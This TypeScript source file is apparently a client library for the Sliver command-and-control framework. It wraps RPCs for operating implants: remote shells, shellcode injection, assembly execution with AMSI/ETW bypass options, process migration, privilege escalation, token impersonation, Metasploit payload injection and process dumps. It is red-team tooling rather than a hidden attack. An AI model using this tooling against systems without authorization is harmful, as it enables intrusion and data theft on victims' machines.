import { createGunzip, gzip as gzipCb } from "node:zlib";
import { promisify } from "node:util";

import { createChannel, createClient, Metadata, type Channel } from "nice-grpc";
import { BehaviorSubject, Subject, filter, map, type Observable } from "rxjs";

import type { SliverClientConfig } from "./config";
import type { BuilderRegistrationOptions } from "./build";
import { RpcStreamOperation, rpcStreamIterator } from "./internal/rpcStream";
import type { ChatChannelOptions, ChatHistoryOptions, ChatPageOptions, ChatSearchOptions, ChatTarget } from "./chat";
import {
  chatChannelId,
  chatChannelName,
  chatChannelSettings,
  chatCursor,
  chatInteger,
  chatOperatorName,
  chatSearchTime,
  chatTarget,
  chatText,
} from "./internal/chat";
import { ChatMessageKind, ChatRole, type ChatEvent } from "./pb/clientpb/chat";
import type {
  ForwardingOperationOptions,
  PortForward,
  PortForwardOptions,
  ReversePortForward,
  ReversePortForwardInfo,
  ReversePortForwardOptions,
  Socks5Proxy,
  Socks5ProxyOptions,
} from "./forwarding";
import { HOST_METRICS_CAPABILITY_HEADER, HOST_METRICS_REGISTRATION_HEADER, type HostMetricsQueryOptions, type HostMetricsStreamOptions } from "./hostMetrics";
import { HostMetricsOperation, hostMetricsIterator, hostMetricsQuery, hostMetricsReadings } from "./internal/hostMetrics";
import { createSliverRpcCredentials } from "./internal/credentials";
import { createPortForward, type ManagedPortForward } from "./internal/portForward";
import {
  createReversePortForward,
  type ManagedReversePortForward,
  requestReversePortForwards,
  requestStopReversePortForward,
} from "./internal/reversePortForward";
import { SocksTunnelLeases, startSocks5Proxy, type ManagedSocks5Proxy } from "./internal/socks5Proxy";
import { operationOptions, operationTimeoutSeconds, OperationAbortedError, OperationTimeoutError, timeoutSecondsToNanoseconds, validateTimeoutSeconds, withTimeoutSignal } from "./internal/timeout";
import { TunnelManager, type TunnelTransportState } from "./internal/tunnelManager";
import type { OperationTimeout } from "./internal/timeout";
import { createBeaconTaskHandle, type BeaconTaskDecoder, type BeaconTaskHandle } from "./beaconTasks";
import {
  BEACON_TASK_MAX_PAYLOAD_BYTES,
  RPC_MESSAGE_BUDGETS,
  RPC_MESSAGE_DOMAINS,
  TUNNEL_STREAM_MAX_PAYLOAD_BYTES,
  WORKBENCH_ARTIFACT_MAX_PAYLOAD_BYTES,
  rpcMessageChannelOptions,
  rpcTlsAuthorityOverride,
  type RpcMessageDomain,
} from "./messageBudget";
import {
  BeaconTask, ImplantConfig, ShellcodeEncoder,
  BuildSpecQuery, BuildSpecRequest, BuildRequest, BuildProfileExecuteRequest,
  Builder, BuilderStatusReport, BuilderStepRef, BuilderStepResult, GenerateReq, GenerateStageReq,
  type BuildSpecKind, type BuildSpecRef, type DeepPartial,
} from "./pb/clientpb/client";
import type {
  BeaconTasks,
  Event,
  Operator,
  Operators,
  Session,
  Sessions,
  Version,
  Beacons,
  Jobs,
  Beacon,
  GenerateSpoofMetadataReq,
  Loot,
  Credential,
  WebContent,
  Compiler,
  Generate,
  HTTPListenerReq,
  StagerListenerReq,
  UniqueWGIP,
} from "./pb/clientpb/client";
import type { Empty, Request as CommonRequest } from "./pb/commonpb/common";
import type { HostMetricsReading, HostMetricsUpdate } from "./pb/clientpb/hostmetrics";
import { SliverRPCDefinition } from "./pb/rpcpb/services";
import type { SliverRPCClient } from "./pb/rpcpb/services";
import { Download, Envelope, Ls, RegisterExtensionReq, RegistryType } from "./pb/sliverpb/sliver";
import type {
  EnvInfo,
  OpenSession,
  Ping,
  Reconfigure,
  RegisterExtension,
  SetEnv,
  UnsetEnv,
} from "./pb/sliverpb/sliver";

const gzip = promisify(gzipCb);

const DEFAULT_TIMEOUT_SECONDS = 30;
const M4_DEFAULT_TIMEOUT_SECONDS = 60;
const M4_IDENTITY_TIMEOUT_SECONDS = 30;
const M4_SECRET_MAX_PAYLOAD_BYTES = 1024 * 1024;
const M4_IMPLANT_CONFIG_MAX_BYTES = 4 * 1024 * 1024;
const M4_IMPLANT_CONFIG_MAX_ASSETS = 128;
const M4_IMPLANT_CONFIG_MAX_C2 = 64;
const M4_IMPLANT_CONFIG_MAX_CANARY_DOMAINS = 256;
const M4_IMPLANT_CONFIG_MAX_EXPORTS = 1_024;
const M4_IMPLANT_CONFIG_MAX_TRAFFIC_ENCODERS = 128;
const REGISTRY_VALUE_MAX_BYTES = 4 * 1024 * 1024;
const M4_REMOTE_HOSTNAME_MAX_CHARACTERS = 255;
const M4_REMOTE_SERVICE_NAME_MAX_CHARACTERS = 256;
const M4_REMOTE_SERVICE_DESCRIPTION_MAX_CHARACTERS = 4_096;
const M4_REMOTE_COMMAND_LINE_MAX_CHARACTERS = 32_767;
const CREDENTIAL_ID_MAX_CHARACTERS = 64;
const CREDENTIAL_METADATA_MAX_CHARACTERS = 256;
const CREDENTIAL_SECRET_MAX_BYTES = 64 * 1024;
const EVENT_RETRY_INITIAL_MS = 500;
const EVENT_RETRY_MAX_MS = 10_000;
const NATIVE_EXTENSION_MAX_BYTES = 32 * 1024 * 1024;
const NATIVE_EXTENSION_TASK_MAX_OVERHEAD_BYTES = 4 * 1024;
const NATIVE_EXTENSION_REGISTRATION_RESPONSE_MAX_BYTES = 64 * 1024;

/** A native extension loaded from bytes in the target process. */
export interface NativeExtensionRegistration {
  name: string;
  data: Buffer;
  os: "windows" | "linux" | "darwin";
  init?: string;
}

export interface SliverEventStreamState {
  status: "stopped" | "connecting" | "connected" | "retrying";
  attempt: number;
  error?: string;
}

export interface HTTPListenerOptions {
  domain?: string;
  host: string;
  port: number;
  website?: string;
  enforceOTP?: boolean;
  longPollTimeoutNanoseconds?: string;
  longPollJitterNanoseconds?: string;
}

export interface HTTPSListenerOptions extends HTTPListenerOptions {
  acme?: boolean;
  cert?: Buffer;
  key?: Buffer;
  randomizeJARM?: boolean;
}

export interface BeaconReconfigureOptions {
  reconnectIntervalNanoseconds?: string;
  intervalNanoseconds?: string;
  jitterNanoseconds?: string;
  c2Uri?: string;
}

export interface SessionNetstatOptions {
  tcp: boolean;
  udp: boolean;
  ip4: boolean;
  ip6: boolean;
  listening: boolean;
}

export interface SessionDownloadFileOptions {
  start?: number;
  stop?: number;
  maxBytes?: number;
  maxLines?: number;
  /** Read the bounded byte window from the end of the file. */
  fromEnd?: boolean;
}

export interface SessionUploadOptions {
  isIOC?: boolean;
  fileName?: string;
  isDirectory?: boolean;
  overwrite?: boolean;
}

export interface SessionGrepOptions {
  recursive?: boolean;
  linesBefore?: number;
  linesAfter?: number;
}

export type SessionRegistryWriteValue =
  | { type: "binary"; value: Buffer }
  | { type: "string"; value: string }
  | { type: "dword"; value: number }
  | { type: "qword"; value: string };

export interface ExecuteOptions {
  path: string;
  args?: string[];
  output?: boolean;
  background?: boolean;
  stdoutPath?: string;
  stderrPath?: string;
  envInheritance?: boolean;
  env?: Readonly<Record<string, string>>;
  useToken?: boolean;
  hideWindow?: boolean;
  parentPid?: number;
}

export interface ExecuteAssemblyOptions {
  arguments?: string[];
  process?: string;
  isDll?: boolean;
  arch?: string;
  className?: string;
  method?: string;
  appDomain?: string;
  parentPid?: number;
  processArgs?: string[];
  inProcess?: boolean;
  runtime?: string;
  amsiBypass?: boolean;
  etwBypass?: boolean;
}

export interface ExecuteShellcodeOptions {
  pid?: number;
  rwxPages?: boolean;
}

export interface SideloadOptions {
  processName?: string;
  args?: string[];
  entryPoint?: string;
  keepAlive?: boolean;
  isDll?: boolean;
  isUnicode?: boolean;
  parentPid?: number;
  processArgs?: string[];
}

export interface SpawnDllOptions {
  processName?: string;
  args?: string[];
  entryPoint?: string;
  keepAlive?: boolean;
}

export interface MigrateOptions {
  pid?: number;
  processName?: string;
  config: ImplantConfig;
  encoder?: ShellcodeEncoder;
  name: string;
}

export interface MsfOptions {
  payload?: string;
  lhost: string;
  lport?: number;
  encoder?: string;
  iterations?: number;
}

export interface MsfRemoteOptions extends MsfOptions {
  pid: number;
}

export interface SshCommandOptions {
  username: string;
  hostname: string;
  port?: number;
  command?: string | string[];
  password?: string;
  privateKey?: Buffer;
  kerberosConfigPath?: string;
  kerberosKeytab?: Buffer;
  kerberosRealm?: string;
}

export interface StartRemoteServiceOptions {
  hostname: string;
  serviceName: string;
  serviceDescription: string;
  binaryPath: string;
  args?: string;
}

export interface RemoveRemoteServiceOptions {
  hostname: string;
  serviceName: string;
}

export interface RunAsOptions {
  username: string;
  processName: string;
  args?: string;
  domain?: string;
  password?: string;
  showWindow?: boolean;
  netOnly?: boolean;
}

export type WindowsLogonType = 2 | 3 | 4 | 5 | 7 | 8 | 9;

export interface MakeTokenOptions {
  username: string;
  password: string;
  domain?: string;
  logonType?: WindowsLogonType;
}

export interface GetSystemOptions {
  config: ImplantConfig;
  hostingProcess?: string;
}

export interface BackdoorOptions {
  filePath: string;
  profileName?: string;
  name?: string;
}

export interface HijackDllOptions {
  referenceDllPath: string;
  targetLocation: string;
  referenceDll?: Buffer;
  targetDll?: Buffer;
  profileName?: string;
  name?: string;
}

export interface Tunnel {
  readonly id: string;
  readonly stdout$: Observable<Buffer>;
  write(data: Buffer | string): Promise<void>;
  close(): Promise<void>;
}

export const SHELL_OUTPUT_BUFFER_DEFAULT_BYTES = 512 * 1024;
export const SHELL_OUTPUT_BUFFER_MAX_BYTES = 4 * 1024 * 1024;
export const SHELL_WRITE_MAX_BYTES = 4 * 1024 * 1024;
export const SHELL_TERMINAL_DIMENSION_MAX = 1_000;
export const SHELL_GRACEFUL_CLOSE_TIMEOUT_MILLISECONDS = 2_000;
const SHELL_WRITE_MAX_PENDING_OPERATIONS = 8;

export interface ShellSessionOptions {
  readonly path: string;
  readonly pty: boolean;
  readonly rows: number;
  readonly cols: number;
  readonly outputBufferBytes?: number;
}

/** Main-process-only handle for one managed session shell. */
export interface ShellSessionHandle {
  readonly id: string;
  readonly pid: number;
  readonly path: string;
  readonly ptyRequested: boolean;
  readonly output: AsyncIterable<Uint8Array>;
  write(chunk: Uint8Array | string): Promise<void>;
  resize(rows: number, cols: number): Promise<void>;
  close(): Promise<void>;
}

class BaseCommands {
  constructor(
    protected readonly rpc: SliverRPCClient,
    protected readonly artifactRpc: SliverRPCClient = rpc,
    protected readonly responseArtifactRpc: SliverRPCClient = artifactRpc,
  ) {}

  protected request(timeoutSeconds: OperationTimeout): CommonRequest {
    return {
      Async: false,
      Timeout: timeoutSecondsToNanoseconds(timeoutSeconds),
      BeaconID: "",
      SessionID: "",
    };
  }

  protected async unary<T>(timeoutSeconds: OperationTimeout, fn: (signal: AbortSignal) => Promise<T>): Promise<T> {
    return withTimeoutSignal(timeoutSeconds, fn);
  }

  ping(nonce: number, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.ping({ Nonce: nonce, Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  ps(fullInfo = false, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.ps({ FullInfo: fullInfo, Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  ls(path = ".", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.ls({ Path: path, Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  download(path: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Buffer> {
    return this.unary(timeoutSeconds, async (signal) => {
      const download = await this.artifactRpc.download(
        { Path: path, Request: this.request(timeoutSeconds) },
        { signal },
      );
      try {
        assertImplantResponse(download.Response?.Err, "Download");
        if (!download.Exists || download.IsDir) {
          throw new Error("Download is unavailable or is not a single file");
        }
        return await decodeBoundedEncodedBytes(
          download.Data,
          download.Encoder,
          RPC_MESSAGE_BUDGETS.artifact.maxReceiveBytes,
          "Download",
        );
      } catch (error) {
        download.Data.fill(0);
        throw error;
      }
    });
  }

  upload(path: string, data: Buffer, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    if (!Buffer.isBuffer(data)) throw new Error("Upload data must be bytes");
    assertBoundedArtifact(data, "Upload");
    const ownedData = Buffer.from(data);
    return this.unary(timeoutSeconds, async (signal) => {
      let payload: Buffer;
      try {
        payload = await gzip(ownedData);
      } finally {
        ownedData.fill(0);
      }
      try {
        return await this.artifactRpc.upload(
          { Path: path, Encoder: "gzip", Data: payload, Request: this.request(timeoutSeconds) },
          { signal },
        );
      } finally {
        payload.fill(0);
      }
    }).finally(() => ownedData.fill(0));
  }

  terminate(pid: number, force = false, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.terminate({ Pid: pid, Force: force, Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  ifconfig(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.ifconfig({ Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  netstat(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.netstat({ Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  cd(path: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) => this.rpc.cd({ Path: path, Request: this.request(timeoutSeconds) }, { signal }));
  }

  pwd(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) => this.rpc.pwd({ Request: this.request(timeoutSeconds) }, { signal }));
  }

  rm(path: string, recursive = false, force = false, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.rm({ Path: path, Recursive: recursive, Force: force, Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  mkdir(path: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.mkdir({ Path: path, Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  processDump(pid: number, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.artifactRpc.processDump({ Pid: pid, Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  runAs(userName: string, processName: string, args: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.runAs(
        { Username: userName, ProcessName: processName, Args: args, Request: this.request(timeoutSeconds) },
        { signal },
      ),
    );
  }

  impersonate(userName: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.impersonate({ Username: userName, Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  revToSelf(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) => this.rpc.revToSelf({ Request: this.request(timeoutSeconds) }, { signal }));
  }

  getSystem(hostingProcess: string, config: ImplantConfig, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.getSystem(
        { HostingProcess: hostingProcess, Config: config, Request: this.request(timeoutSeconds) },
        { signal },
      ),
    );
  }

  /**
   * Execute arbitrary shellcode (aka "task" in Sliver terminology).
   *
   * Note: For beacon interactions this will queue an async task; use the
   * returned Response.TaskID to fetch results.
   */
  task(
    pid: number,
    shellcode: Buffer,
    encoder = "",
    rwxPages = false,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return this.unary(timeoutSeconds, (signal) =>
      this.artifactRpc.task(
        {
          Pid: pid,
          Data: shellcode,
          Encoder: encoder,
          RWXPages: rwxPages,
          Request: this.request(timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  msf(
    payload: string,
    lhost: string,
    lport: number,
    encoder = "",
    iterations = 0,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.msf(
        { Payload: payload, LHost: lhost, LPort: lport, Encoder: encoder, Iterations: iterations, Request: this.request(timeoutSeconds) },
        { signal },
      ),
    );
  }

  msfRemote(
    pid: number,
    payload: string,
    lhost: string,
    lport: number,
    encoder = "",
    iterations = 0,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.msfRemote(
        { PID: pid, Payload: payload, LHost: lhost, LPort: lport, Encoder: encoder, Iterations: iterations, Request: this.request(timeoutSeconds) },
        { signal },
      ),
    );
  }

  executeAssembly(assembly: Buffer, args: string[] = [], process = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.artifactRpc.executeAssembly(
        { Assembly: assembly, Arguments: args, Process: process, Request: this.request(timeoutSeconds) },
        { signal },
      ),
    );
  }

  migrate(pid: number, config: ImplantConfig, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.rpc.migrate({ Pid: pid, Config: config, Request: this.request(timeoutSeconds) }, { signal }),
    );
  }

  execute(exe: string, args: string[] = [], output = true, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = this.request(timeoutSeconds);
    const rpc = !request.Async && output ? this.responseArtifactRpc : this.rpc;
    return this.unary(timeoutSeconds, (signal) =>
      rpc.execute({ Path: exe, Args: args, Output: output, Request: request }, { signal }),
    );
  }

  sideload(
    data: Buffer,
    processName: string,
    args: string[] = [],
    entryPoint: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return this.unary(timeoutSeconds, (signal) =>
      this.artifactRpc.sideload(
        { Data: data, ProcessName: processName, Args: args, EntryPoint: entryPoint, Request: this.request(timeoutSeconds) },
        { signal },
      ),
    );
  }

  spawnDll(
    data: Buffer,
    entrypoint: string,
    processName: string,
    args: string[] = [],
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return this.unary(timeoutSeconds, (signal) =>
      this.artifactRpc.spawnDll(
        { Data: data, EntryPoint: entrypoint, ProcessName: processName, Args: args, Request: this.request(timeoutSeconds) },
        { signal },
      ),
    );
  }

  screenshot(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.unary(timeoutSeconds, (signal) =>
      this.artifactRpc.screenshot({ Request: this.request(timeoutSeconds) }, { signal }),
    );
  }
}

export class InteractiveBeacon extends BaseCommands {
  private readonly taskResult$: Observable<Event>;
  private readonly beaconId: string;
  private readonly taskContentRpc: SliverRPCClient;

  constructor(rpc: SliverRPCClient, taskResult$: Observable<Event>, beaconId: string);
  constructor(
    rpc: SliverRPCClient,
    artifactRpc: SliverRPCClient,
    taskResult$: Observable<Event>,
    beaconId: string,
  );
  constructor(
    rpc: SliverRPCClient,
    artifactRpc: SliverRPCClient,
    taskContentRpc: SliverRPCClient,
    taskResult$: Observable<Event>,
    beaconId: string,
  );
  constructor(
    rpc: SliverRPCClient,
    artifactRpcOrTaskResults: SliverRPCClient | Observable<Event>,
    taskContentRpcOrTaskResultsOrBeaconId: SliverRPCClient | Observable<Event> | string,
    taskResultsOrBeaconId?: Observable<Event> | string,
    explicitBeaconId?: string,
  ) {
    const usingDedicatedTaskContentClient = explicitBeaconId !== undefined;
    const usingSeparateArtifactClient = taskResultsOrBeaconId !== undefined;
    const artifactRpc = usingSeparateArtifactClient ? artifactRpcOrTaskResults as SliverRPCClient : rpc;
    super(rpc, artifactRpc);
    this.taskContentRpc = usingDedicatedTaskContentClient
      ? taskContentRpcOrTaskResultsOrBeaconId as SliverRPCClient
      : artifactRpc;
    this.taskResult$ = (usingDedicatedTaskContentClient
      ? taskResultsOrBeaconId
      : usingSeparateArtifactClient
        ? taskContentRpcOrTaskResultsOrBeaconId
        : artifactRpcOrTaskResults) as Observable<Event>;
    this.beaconId = explicitBeaconId
      ?? (usingSeparateArtifactClient ? taskResultsOrBeaconId : taskContentRpcOrTaskResultsOrBeaconId) as string;
  }

  protected request(timeoutSeconds: OperationTimeout): CommonRequest {
    return {
      Async: true,
      Timeout: timeoutSecondsToNanoseconds(timeoutSeconds),
      BeaconID: this.beaconId,
      SessionID: "",
    };
  }

  /** Attach to a queued task without queueing another remote operation. */
  beaconTask<T>(
    taskId: string,
    decoder: BeaconTaskDecoder<T>,
    options: { readonly timeoutSeconds?: number } = {},
  ): BeaconTaskHandle<T> {
    return createBeaconTaskHandle({
      taskId, beaconId: this.beaconId, decoder,
      getRpc: () => this.taskContentRpc,
      events: this.taskResult$,
      defaultTimeoutSeconds: options.timeoutSeconds,
      cancel: (id, options) => withTimeoutSignal(options, (signal) =>
        this.artifactRpc.cancelBeaconTask({ ID: id }, { signal })),
    });
  }

  async lsTask(path = ".", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const lsTask = await super.ls(path, timeoutSeconds);
    if (lsTask.Response?.Err) {
      throw new Error(lsTask.Response.Err);
    }
    const taskId = lsTask.Response?.TaskID;
    if (!taskId) {
      throw new Error("Missing beacon task id");
    }
    return {
      ...this.beaconTask(taskId, Ls, { timeoutSeconds: operationTimeoutSeconds(timeoutSeconds) }),
      id: taskId,
      wait: async (waitTimeoutSeconds = timeoutSeconds) => {
        const taskContent = await waitForBeaconTaskContent(
          this.taskResult$,
          this.taskContentRpc,
          taskId,
          operationOptions(waitTimeoutSeconds, operationTimeoutSeconds(timeoutSeconds)),
        );
        return Ls.decode(taskContent.Response);
      },
    };
  }

  async ls(path = ".", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const operation = { timeoutSeconds: operationTimeoutSeconds(timeoutSeconds), signal };
      const task = await this.lsTask(path, operation);
      return task.wait(operation);
    });
  }

  override async download(path: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Buffer> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.downloadWithOptions(path, {
      timeoutSeconds: operationTimeoutSeconds(timeoutSeconds), signal,
    }));
  }

  private async downloadWithOptions(path: string, timeoutSeconds: OperationTimeout): Promise<Buffer> {
    const queued = await this.unary(timeoutSeconds, (signal) =>
      this.artifactRpc.download(
        {
          Path: path,
          MaxBytes: String(BEACON_TASK_MAX_PAYLOAD_BYTES + 1),
          RestrictedToFile: true,
          Request: this.request(timeoutSeconds),
        },
        { signal },
      ),
    );
    if (queued.Response?.Err) throw new Error(queued.Response.Err);
    const taskId = queued.Response?.TaskID;
    if (!taskId) throw new Error("Missing beacon task id");

    const task = await waitForBeaconTaskContent(
      this.taskResult$,
      this.taskContentRpc,
      taskId,
      timeoutSeconds,
    );
    let download: Download;
    try {
      download = Download.decode(task.Response);
    } finally {
      task.Response.fill(0);
    }
    try {
      assertImplantResponse(download.Response?.Err, "Download");
      if (!download.Exists || download.IsDir) {
        throw new Error("Download is unavailable or is not a single file");
      }
      return await decodeBoundedEncodedBytes(
        download.Data,
        download.Encoder,
        BEACON_TASK_MAX_PAYLOAD_BYTES,
        "Download",
      );
    } catch (error) {
      download.Data.fill(0);
      throw error;
    }
  }
}

export class InteractiveSession extends BaseCommands {
  private readonly tunnels: TunnelManager;
  private readonly sessionId: string;

  constructor(rpc: SliverRPCClient, tunnels: TunnelManager, sessionId: string);
  constructor(
    rpc: SliverRPCClient,
    artifactRpc: SliverRPCClient,
    tunnels: TunnelManager,
    sessionId: string,
  );
  constructor(
    rpc: SliverRPCClient,
    artifactRpc: SliverRPCClient,
    responseArtifactRpc: SliverRPCClient,
    tunnels: TunnelManager,
    sessionId: string,
  );
  constructor(
    rpc: SliverRPCClient,
    artifactRpcOrTunnels: SliverRPCClient | TunnelManager,
    responseArtifactRpcOrTunnelsOrSessionId: SliverRPCClient | TunnelManager | string,
    tunnelsOrSessionId?: TunnelManager | string,
    explicitSessionId?: string,
  ) {
    const usingResponseArtifactClient = explicitSessionId !== undefined;
    const usingSeparateArtifactClient = tunnelsOrSessionId !== undefined;
    const artifactRpc = usingSeparateArtifactClient ? artifactRpcOrTunnels as SliverRPCClient : rpc;
    const responseArtifactRpc = usingResponseArtifactClient
      ? responseArtifactRpcOrTunnelsOrSessionId as SliverRPCClient
      : artifactRpc;
    super(rpc, artifactRpc, responseArtifactRpc);
    this.tunnels = (usingResponseArtifactClient
      ? tunnelsOrSessionId
      : usingSeparateArtifactClient
        ? responseArtifactRpcOrTunnelsOrSessionId
        : artifactRpcOrTunnels) as TunnelManager;
    this.sessionId = explicitSessionId
      ?? (usingSeparateArtifactClient ? tunnelsOrSessionId : responseArtifactRpcOrTunnelsOrSessionId) as string;
  }

  protected request(timeoutSeconds: OperationTimeout): CommonRequest {
    return {
      Async: false,
      Timeout: timeoutSecondsToNanoseconds(timeoutSeconds),
      BeaconID: "",
      SessionID: this.sessionId,
    };
  }

  async shell(path: string, pty = true, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Tunnel> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.openShell(path, pty, {
      timeoutSeconds: operationTimeoutSeconds(timeoutSeconds), signal,
    }), (handle) => handle.close());
  }

  private async openShell(path: string, pty: boolean, timeoutSeconds: OperationTimeout): Promise<Tunnel> {
    // Keep observing late creation results after the outer deadline settles so
    // their owned tunnel IDs can still be retired and closed.
    const signal = operationOptions(timeoutSeconds).signal!;
    const tunnel = await this.rpc.createTunnel({ SessionID: this.sessionId }, { signal });
    if (!tunnel?.TunnelID) {
      throw new Error("Failed to create tunnel");
    }
    if (tunnel.SessionID && tunnel.SessionID !== this.sessionId) throw new Error("Mismatched shell session");
    const tunnelId = tunnel.TunnelID;

    // Subscribe first so we don't miss early data.
    const stdout$ = this.tunnels.subscribe(tunnelId, { exclusive: true }).pipe(
      filter((msg) => msg.TunnelID === tunnelId),
      filter((msg) => msg.Data.length > 0),
      map((msg) => msg.Data),
    );

    let writeTail: Promise<void> = Promise.resolve();
    let pendingWriteOperations = 0;
    let pendingWriteBytes = 0;

    const rejectedWrite = (error: unknown): Promise<never> => {
      const rejected = Promise.reject(error);
      void rejected.catch(() => undefined);
      return rejected;
    };

    try {
      // Bind tunnel to the tunnel stream.
      await this.tunnels.bind(tunnelId, this.sessionId, operationOptions(timeoutSeconds).signal);

      // Ask the implant to open a shell on the bound tunnel.
      const shell = await this.unary(timeoutSeconds, (signal) =>
        this.rpc.shell(
          {
            Path: path,
            EnablePTY: pty,
            Pid: 0,
            Rows: 0,
            Cols: 0,
            TunnelID: tunnelId,
            Request: this.request(timeoutSeconds),
          },
          { signal },
        ),
      );
      if (shell.Response?.Err) throw new Error("Shell was rejected by the target");
    } catch (error) {
      this.tunnels.cancelTunnel(tunnelId);
      await this.unary(DEFAULT_TIMEOUT_SECONDS, (signal) =>
        this.rpc.closeTunnel({ TunnelID: tunnelId, SessionID: this.sessionId }, { signal }),
      ).catch(() => undefined);
      if (error instanceof OperationAbortedError || error instanceof OperationTimeoutError) throw error;
      throw new Error("Unable to start shell session");
    }

    return {
      id: tunnelId,
      stdout$,
      write: (data: Buffer | string) => {
        let bytes: Buffer;
        try {
          bytes = shellWriteBytes(data);
        } catch (error) {
          return rejectedWrite(error);
        }
        const writeCost = Math.max(bytes.length, 1);
        if (
          pendingWriteOperations >= SHELL_WRITE_MAX_PENDING_OPERATIONS
          || pendingWriteBytes + writeCost > SHELL_WRITE_MAX_BYTES
        ) {
          bytes.fill(0);
          return rejectedWrite(new Error("Shell write exceeded its bounded queue"));
        }
        pendingWriteOperations += 1;
        pendingWriteBytes += writeCost;
        const operation = writeTail.then(async () => {
          try {
            for (let offset = 0; offset < bytes.length; offset += TUNNEL_STREAM_MAX_PAYLOAD_BYTES) {
              await this.tunnels.send({
                TunnelID: tunnelId,
                SessionID: this.sessionId,
                Data: bytes.subarray(offset, offset + TUNNEL_STREAM_MAX_PAYLOAD_BYTES),
              });
            }
          } catch {
            throw new Error("Unable to write to shell session");
          } finally {
            bytes.fill(0);
            pendingWriteOperations -= 1;
            pendingWriteBytes -= writeCost;
          }
        });
        // v1 callers treated write() as fire-and-forget. Keep the returned
        // promise observable to newer callers without creating an unhandled
        // rejection when an older caller ignores it.
        writeTail = operation.catch(() => undefined);
        return operation;
      },
      close: async () => {
        this.tunnels.cancelTunnel(tunnelId);
        await this.unary(DEFAULT_TIMEOUT_SECONDS, (signal) =>
          this.rpc.closeTunnel({ TunnelID: tunnelId, SessionID: this.sessionId }, { signal }),
        );
      },
    };
  }
}

export class SliverClient {
  static readonly EVENT_BEACON_REGISTERED = "beacon-registered";
  static readonly EVENT_BEACON_TASKRESULT = "beacon-taskresult";
  static readonly EVENT_CHAT = "operator-chat";

  private readonly empty = {};
  private readonly rpcClients: Partial<Record<RpcMessageDomain, SliverRPCClient>> = {};
  private readonly channels: Partial<Record<RpcMessageDomain, Channel>> = {};

  private eventsAbort: AbortController | null = null;
  private tunnels: TunnelManager | null = null;
  private tunnelStateSubscription?: { unsubscribe(): void };
  private readonly tunnelStreamStateSubject = new BehaviorSubject<TunnelTransportState>({
    status: "stopped", generation: 0,
  });
  readonly tunnelStreamState$ = this.tunnelStreamStateSubject.asObservable();
  private lifecycleTail: Promise<void> = Promise.resolve();
  private readonly managedPortForwards = new Set<ManagedPortForward>();
